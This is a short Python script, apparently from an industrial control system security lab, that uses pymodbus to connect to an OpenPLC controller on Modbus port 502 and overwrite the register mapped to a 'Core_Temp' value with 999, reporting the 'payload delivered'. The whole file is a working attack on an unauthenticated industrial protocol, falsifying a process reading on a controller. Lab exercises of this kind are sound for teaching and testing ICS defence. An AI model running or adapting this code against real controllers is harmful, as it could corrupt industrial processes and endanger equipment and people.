from pymodbus.client import ModbusTcpClient

# Re-insert your specific lab IP here
TARGET_IP = "10.29.158.97" 
MODBUS_PORT = 502

print(f"Attempting to connect to OpenPLC target at {TARGET_IP}:{MODBUS_PORT}...")

try:
    # 1. Connect to the target
    client = ModbusTcpClient(TARGET_IP, port=MODBUS_PORT)
    connection = client.connect()
    
    if connection:
        print("[SUCCESS] Network connection established. Port 502 is open.")
        
        # 2. Overwrite %MW0 (Core_Temp) with 999
        # Changed address from 0 to 1024 to properly target OpenPLC %MW0 mapping
        response = client.write_register(address=1024, value=999)

        if not response.isError():
            print("[SUCCESS] Payload delivered. Core Temperature forced to 999°C.")
        else:
            print("[ERROR] Connected, but failed to write payload. Check OpenPLC logic.")
            
        client.close()
    else:
        print("[FAILED] Could not connect. The firewall might be blocking Port 502.")

# You MUST have this block to close the 'try:' statement
except Exception as e:
    print(f"[CRITICAL ERROR] {e}")